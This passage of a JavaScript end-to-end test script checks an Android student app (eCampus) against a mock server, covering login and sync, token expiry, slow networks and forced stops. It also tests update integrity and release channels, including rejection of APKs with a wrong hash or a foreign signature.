    check('identifiant et mot de passe saisis', typed.every(Boolean), 'saisie impossible');
    await l.tap('document.querySelector("form input[type=password]").form.querySelector("[type=submit], button")');
    l.close();
    let o = null;
    for (let i = 0; i < 60; i++) {
      await sleep(2000);
      if (/LoginActivity/.test(top()) && i % 5 === 4) {
        // Page intermédiaire (consentement) : on dit où l'on est, sans rien lire d'autre.
        try {
          const x = await devtools((u) => !u.startsWith('https://localhost'), 2);
          // Consentement de l'établissement : accepté sans mémoriser le choix.
          const ok = await x.js('(()=>{const b=document.querySelector("[name=_eventId_proceed]"),o=document.querySelector("[value=_shib_idp_doNotRememberConsent]"); if(!b||!o) return false; o.checked=true; b.click(); return true})()');
          console.log(ok ? '       consentement accepté sans mémoriser' : `       encore sur : ${await where(x)}`); x.close();
        } catch { /* page fermée */ }
      }
      o = await p.js('fetch("/api/overview").then(r=>r.json()).then(o=>({tok:o.setup.tokenSet,creds:!!o.setup.creds.stored,run:o.sync.running,err:o.sync.error,n:o.assignments.length,ical:o.setup.ical,icalErr:o.setup.icalError}))').catch(() => null);
      if (o?.tok && !o.run && o.n > 0) break;
    }
    check(`connecté, identifiants gardés, synchro faite (${o?.n} devoirs)`, o?.tok && o.creds && !o.err, JSON.stringify({ ...o, n: undefined }));
    const g = await p.js('fetch("/api/grades").then(r=>r.json()).then(g=>({configured:g.status.configured,error:g.status.error,semestres:g.semesters.length,ressources:g.bulletin?.modules.length ?? 0,ues:g.bulletin?.ues.length ?? 0}))');
    check(`bulletin ScoDoc lu (${g.semestres} semestre(s), ${g.ues} compétences, ${g.ressources} ressources et SAÉ)`, !g.error && g.semestres > 0, g.error);
    if (ical) {
      // Lien enregistré, puis appli fermée et rouverte : la synchro de l'ouverture relit l'emploi du temps.
      const put = await p.js(`fetch("/api/settings/ical",{method:"PUT",body:JSON.stringify({url:${JSON.stringify(ical)}})}).then(r=>r.json()).then(j=>j.ok?"ok":j.error)`);
      check('lien d\'emploi du temps accepté', put === 'ok', put);
      p.close();
      p = await launch(6000);
      const s2 = await settled(p, 180000);
      const ic = await p.js('fetch("/api/overview").then(r=>r.json()).then(o=>({err:o.setup.icalError,n:o.setup.icalEvents}))');
      check(`emploi du temps relu à l'ouverture (${ic.n} séances)`, !ic.err && !s2.error, ic.err ?? s2.error);
      const g2 = await p.js('fetch("/api/grades").then(r=>r.json()).then(g=>g.status.error)');
      check('bulletin relu à l\'ouverture', !g2, g2);
    }
    p.close();
  },
  async expire() {
    console.log('== Token expiré');
    await fetch(`${MOCK}/__rotate`);
    const p = await launch(4000);
    const o = await settled(p);
    check('erreur invalidtoken et données gardées', o.error === 'invalidtoken' && o.n > 0, JSON.stringify(o));
    const b = await p.js('document.querySelector(".banner.err")?.textContent ?? "aucune"');
    check('bannière « reconnecte-toi » visible', /expiré/.test(b), b);
    p.close();
    // Le jeton d'origine redevient valable pour les cas suivants.
    await fetch(`${MOCK}/__rotate?to=0123456789abcdef0123456789abcdef`);
  },
  async lent() {
    console.log('== Réseau très lent (réponses à 25 s, délai de l\'appli : 20 s)');
    await fetch(`${MOCK}/__slow?ms=25000`);
    try {
      const p = await launch(4000);
      // Détail en cas de lenteur : un appel de plugin trivial, puis une requête SQLite triviale (fil des plugins ou base).
      const detail = await p.js(`(async () => { const t = async (f) => { const t0 = performance.now(); try { await f(); } catch { /* mesure seule */ }
        return Math.round(performance.now() - t0); };
        return { plugin: await t(() => Capacitor.Plugins.Ecampus.hasToken()),
          sqlite: await t(() => Capacitor.Plugins.CapacitorSQLite.query({ database: 'ecampus', statement: 'SELECT 1', values: [], readonly: false })) }; })()`);
      const [o, ms] = await timed(p, overview);
      check(`écran lisible pendant la synchro (lecture ${ms} ms, ouverture ${p.started} ms ; plugin ${detail?.plugin} ms, SQLite ${detail?.sqlite} ms)`, ms < 3000 && o.n > 0, `${ms} ms`);
      await sleep(30000);
      const o2 = await p.js(overview);
      check('synchro arrêtée au délai, rien de bloqué', o2.running === false && !!o2.error, JSON.stringify(o2));
      p.close();
    } finally { await fetch(`${MOCK}/__slow?ms=0`); }
  },
  async tue() {
    console.log('== Appli tuée pendant la synchro');
    await fetch(`${MOCK}/__slow?ms=700`);
    let p = await launch(1000);
    await syncNow(p); await sleep(5000); p.close();
    adb('shell', 'am', 'force-stop', PKG);
    await fetch(`${MOCK}/__slow?ms=0`);
    p = await launch(4000);
    const o = await settled(p);
    const last = await p.js('fetch("/api/overview").then(r=>r.json()).then(o=>o.sync)');
    check('après redémarrage, synchro reprise et terminée', o.running === false && !o.error && o.n > 0, JSON.stringify(last));
    p.close();
  },
  // Mise à jour hors Play Store. Demande UPDATE_APK : APK de test construit avec ECAMPUS_VERSION_CODE=9000099
  // (bash tools/build-apk.sh test). Le faux eCampus sert MOCK_UPDATE_DIR ; on y pose manifeste et APK.
  // Mise à jour depuis une version publiée : OLD_APK (APK de test de cette version), puis NEW_APK par-dessus.
  async anciennebase() {
    console.log('== Mise à jour depuis une version publiée : données gardées, aucune rafale d\'alertes');
    const { OLD_APK, NEW_APK } = process.env;
    if (!OLD_APK || !NEW_APK) { check('OLD_APK et NEW_APK fournis', false, 'variables absentes'); return; }
    const version = () => adb('shell', 'dumpsys', 'package', PKG).match(/versionName=(\S+)/)?.[1];
    const alerts = () => adb('shell', 'dumpsys', 'notification', '--noredact').split('NotificationRecord(').filter((x) => x.includes(`pkg=${PKG}`)).map((x) => x.match(/android.title=String \((.*?)\)/)?.[1]).filter(Boolean);
    tryAdb('uninstall', PKG);
    adb('install', OLD_APK);
    tryAdb('shell', 'pm', 'grant', PKG, 'android.permission.POST_NOTIFICATIONS');
    // Avant la mise à jour : un devoir déjà noté, un retard, une prolongation et un test, que l'ancienne version ne connaît pas.
    await fetch(`${MOCK}/__feedback?assign=1011`);
    await fetch(`${MOCK}/__prof?assign=1012&due=-72`);
    await fetch(`${MOCK}/__prof?assign=1021&ext=200`);
    await fetch(`${MOCK}/__quiz?cmid=7001&closes=200`);
    await CASES.connexion();
    let p = await launch(); await settled(p); await syncNow(p);
    const from = version();
    const put = (path, b) => p.js(`fetch(${JSON.stringify(path)},{method:"PUT",body:${JSON.stringify(JSON.stringify(b))}}).then(r=>r.status)`);
    check('note et nom de matière enregistrés', await put('/api/assignments/1010/note', { body: 'note d\'avant é' }) === 200 && await put('/api/courses/101/alias', { alias: 'Maths gardées' }) === 200, 'refusés');
    const read = 'fetch("/api/overview").then(r=>r.json()).then(async o=>({n:o.assignments.length,c:o.courses.map(c=>c.name),note:(await (await fetch("/api/assignments/1010")).json()).note,err:o.sync.error,tok:o.setup.tokenSet}))';
    const before = await p.js(read);
    p.close(); adb('shell', 'input', 'keyevent', 'KEYCODE_HOME');
    const shown = alerts();
    adb('install', '-r', NEW_APK);
    check(`version ${from} remplacée par ${version()}`, from !== version(), from);
    p = await launch(6000);
    const after = await p.js(read);
    check('ouverte : session, devoirs, note et nom de matière gardés', after.tok && after.n > 0 && after.note === before.note && after.c.includes('Maths gardées'), `${JSON.stringify(before)} -> ${JSON.stringify(after)}`);
    await settled(p); await syncNow(p); await syncNow(p);
    const o = await p.js(read);
    check('deux synchros sans erreur', !o.err && o.n > 0, JSON.stringify(o));
    const fresh = alerts().filter((t) => !shown.includes(t));
    check(`aucune alerte due à la mise à jour (${fresh.length})`, fresh.length === 0, fresh.join(' | '));
    p.close();
    // Appli fermée, rien n'a changé depuis : toujours rien.
    p = await launch(); await p.js('Capacitor.Plugins.Ecampus.runBackgroundNow()'); p.close();
    adb('shell', 'input', 'keyevent', 'KEYCODE_HOME'); await sleep(60000);
    const later = alerts().filter((t) => !shown.includes(t));
    check(`synchro appli fermée : aucune alerte non plus (${later.length})`, later.length === 0, later.join(' | '));
  },
  async maj() {
    console.log('== Mise à jour de l\'appli (manifeste, empreinte, signature, installateur Android)');
    const newer = process.env.UPDATE_APK;
    if (!newer) { check('UPDATE_APK fourni', false, 'variable absente'); return; }
    const dir = updateDir();
    rmSync(dir, { recursive: true, force: true });
    const publish = (apk, over) => publishApk(dir, apk, { versionCode: 9000099, versionName: '9.0.0', ...over });
    const nat = (m) => `Capacitor.Plugins.Ecampus.${m}().then(r=>({ok:true,...r}),e=>({ok:false,code:e.code}))`;
    adb('shell', 'appops', 'set', PKG, 'REQUEST_INSTALL_PACKAGES', 'default');
    let p = await launch(4000);

    let r = await p.js(nat('updateCheck'));
    check('rien de publié : pas de mise à jour, pas d\'erreur', r.ok && r.published === false && r.available === false, JSON.stringify(r));

    publish(newer);
    r = await p.js(nat('updateCheck'));
    check('version 9.0.0 annoncée (redirection suivie)', r.ok && r.available === true && r.versionName === '9.0.0', JSON.stringify(r));

    publish(newer, { sha256: '0'.repeat(64) });
    r = await p.js(nat('updateInstall'));
    check('empreinte fausse : refusé', !r.ok && r.code === 'hash', JSON.stringify(r));

    publish(newer, { versionCode: 9000199 });
    r = await p.js(nat('updateInstall'));
    check('version annoncée différente de l\'APK : refusé', !r.ok && r.code === 'rejected', JSON.stringify(r));

    // Même APK re-signé par une autre clé : Android refuserait la mise à jour, l'appli doit refuser avant.
    publish(resign(newer, dir));
    r = await p.js(nat('updateInstall'));
    check('APK signé par une autre clé : refusé', !r.ok && r.code === 'rejected', JSON.stringify(r));

    publish(newer);
    const [r1, r2] = await p.js(`Promise.all([${nat('updateInstall')}, ${nat('updateInstall')}])`);
    check('deux installations en même temps : la seconde refusée', !r2.ok && r2.code === 'busy', JSON.stringify(r2));
    check('sans autorisation d\'installer : refusé, autorisation demandée', !r1.ok && r1.code === 'permission', JSON.stringify(r1));
    // Retour à l'appli (l'image ATD n'a pas d'appli Réglages : rien ne s'ouvre au-dessus).
    p.close();
    adb('shell', 'am', 'start', '-W', '-n', `${PKG}/io.github.sphyserx.ecampus.MainActivity`);
    await sleep(1500);
    p = await page();

    adb('shell', 'appops', 'set', PKG, 'REQUEST_INSTALL_PACKAGES', 'allow');
    // Par l'interface : Réglages, « Rechercher », puis « Installer » (updateCheck et updateInstall du natif).
    check('Réglages ouverts', await openSettings(p), 'feuille fermée');
    check('« Rechercher » touché', await p.tap(button('/^Rechercher$/')), 'absent');
    check('version 9.0.0 annoncée à l\'écran, « Installer » proposé', await p.until(button('/^Installer$/'), 20000), await p.js('document.querySelector("dialog[open]")?.innerText.slice(0,300)'));
    await p.tap(button('/^Installer$/'));
    check('APK vérifié, installateur Android ouvert (confirmation demandée)', await installerOpen(), topActivity().trim());

    p.close();
    check('mise à jour installée après confirmation (versionCode 9000099)', await confirmInstall(9000099), adb('shell', 'dumpsys', 'package', PKG).match(/versionCode=\d+/)?.[0]);
    p = await launch(5000);
    const o = await p.js(overview);
    check('données gardées après la mise à jour', o?.n > 0, JSON.stringify(o));
    r = await p.js(nat('updateCheck'));
    check('appli à jour : plus rien de proposé', r.ok && r.available === false && r.current === 9000099, JSON.stringify(r));
    const left = adb('shell', 'run-as', PKG, 'ls', 'files/maj').trim();
    check('APK téléchargé effacé une fois la mise à jour faite', left === '', left);
    p.close();
    adb('shell', 'appops', 'set', PKG, 'REQUEST_INSTALL_PACKAGES', 'default');
    rmSync(dir, { recursive: true, force: true });
  },
  // Canaux stable et dev. Demande UPDATE_APK (9000099, comme maj) et UPDATE_APK_DEV : APK de test dont versionName et VERSION
  // valent 9.0.0-dev.2 (versionCode 9000002, calculé). Laisse la version dev installée.
  async canaux() {
    console.log('== Canaux de mise à jour');
    const { UPDATE_APK: stable, UPDATE_APK_DEV: dev } = process.env;
    if (!stable || !dev) { check('UPDATE_APK et UPDATE_APK_DEV fournis', false, 'variable absente'); return; }
    const S1 = updateDir(), D1 = updateDir('dev');
    const clean = () => { for (const d of [S1, D1]) rmSync(d, { recursive: true, force: true }); };
    const STABLE = { versionCode: 9000099, versionName: '9.0.0' }, OLD = { versionCode: 17, versionName: '1.0.1' }, DEV = { versionCode: 9000002, versionName: '9.0.0-dev.2' };
    const nat = (m, channel) => `Capacitor.Plugins.Ecampus.${m}(${channel === undefined ? '' : JSON.stringify({ channel })}).then(r=>({ok:true,...r}),e=>({ok:false,code:e.code}))`;
    clean();
    adb('shell', 'appops', 'set', PKG, 'REQUEST_INSTALL_PACKAGES', 'allow');
    let p = await launch(4000);
    const seen = async (channel) => { const r = await p.js(nat('updateCheck', channel)); return !r.ok ? r.code : r.available ? r.versionName : r.published ? 'à jour' : 'rien'; };

    publishApk(D1, dev, DEV);
    for (const c of ['stable', undefined, 'beta', 'http://exemple.test/']) check(`canal ${c} : la version dev n'est pas vue`, await seen(c) === 'rien', await seen(c));
    check('canal dev, sans stable publiée : version dev proposée', await seen('dev') === '9.0.0-dev.2', await seen('dev'));
    publishApk(S1, stable, OLD);
    check('stable plus ancienne : à jour en stable, version dev en dev', await seen('stable') === 'à jour' && await seen('dev') === '9.0.0-dev.2', `${await seen('stable')}, ${await seen('dev')}`);
    publishApk(S1, stable, STABLE);
    check('stable plus haute que la version dev : proposée sur les deux canaux', await seen('stable') === '9.0.0' && await seen('dev') === '9.0.0', `${await seen('stable')}, ${await seen('dev')}`);
    rmSync(D1, { recursive: true, force: true });
    check('canal dev sans version dev : la stable est proposée', await seen('dev') === '9.0.0', await seen('dev'));

    publishApk(S1, stable, OLD);
    publishApk(D1, resign(dev, D1), DEV);
    let r = await p.js(nat('updateInstall', 'dev'));
    check('canal dev, APK signé par une autre clé : refusé', !r.ok && r.code === 'rejected', JSON.stringify(r));
    publishApk(D1, dev, DEV);
    r = await p.js(nat('updateInstall', 'stable'));
    check('canal stable : la version dev ne s\'installe pas', !r.ok && r.code === 'none', JSON.stringify(r));

    // Par l'interface : choix, texte, choix gardé après fermeture, installation.
    const sheet = () => p.js('document.querySelector("dialog[open]")?.innerText ?? ""');
    const pressed = () => p.js('[...document.querySelectorAll("dialog[open] [aria-label=\\"Canal de mise à jour\\"] button")].find((b) => b.getAttribute("aria-pressed") === "true")?.innerText');
    check('Réglages ouverts', await openSettings(p), 'feuille fermée');
    check('Stable choisi au départ', await pressed() === 'Stable', await pressed());
    check('« Dev » touché', await p.tap(button('/^Dev$/')), 'absent');
    check('« Installer » proposé aussitôt', await p.until(button('/^Installer$/'), 20000), await sheet());
    check('version dev et avertissement affichés', /9\.0\.0-dev\.2 disponible/.test(await sheet()) && /bugs possibles/.test(await sheet()), await sheet());
    p.close();
    adb('shell', 'am', 'force-stop', PKG);
    p = await launch(4000);
    await openSettings(p);
    check('appli fermée puis rouverte : Dev toujours choisi', await pressed() === 'Dev', await pressed());
    if (!(await p.until(button('/^Installer$/'), 5000))) await p.tap(button('/^Rechercher$/'));
    await p.until(button('/^Installer$/'), 20000);
    await p.tap(button('/^Installer$/'));
    check('installateur Android ouvert', await installerOpen(), topActivity().trim());
    p.close();
    check('version dev installée (versionCode 9000002)', await confirmInstall(9000002), adb('shell', 'dumpsys', 'package', PKG).match(/versionCode=\d+/)?.[0]);

    p = await launch(5000, { keepNotice: true });
    const o = await p.js(overview);
    check('données gardées', o?.n > 0, JSON.stringify(o));
    check('nouveautés de la version préparée affichées', await p.until('/Nouveautés/.test(document.querySelector("dialog[open]")?.innerText ?? "") && /9\\.0\\.0/.test(document.querySelector("dialog[open]").innerText)', 10000), await sheet());
    await p.tap(button('/^Continuer$/'));
    await sleep(800);
    await openSettings(p);
    await p.tap(button('/^Stable$/'));
    await sleep(3000);
    check('retour en stable, stable plus ancienne : rien n\'est proposé, l\'appli dit qu\'elle garde la version dev', /Appli à jour/.test(await sheet()) && /Tu gardes la 9\.0\.0-dev\.2 jusqu'à la prochaine version stable/.test(await sheet()), await sheet());
    publishApk(S1, stable, STABLE);
    check('stable suivante publiée : proposée', await seen('stable') === '9.0.0', await seen('stable'));
    p.close();
    adb('shell', 'appops', 'set', PKG, 'REQUEST_INSTALL_PACKAGES', 'default');
    clean();
  },
};
for (const c of (process.argv.length > 2 ? process.argv.slice(2) : Object.keys(CASES).filter((k) => !['redemarrage', 'anciennebase', 'maj', 'canaux', 'reel', 'moodle', 'moodlegros'].includes(k)))) await CASES[c]();
console.log(fails ? `${fails} échec(s)` : 'tout est OK');
process.exit(fails ? 1 : 0);
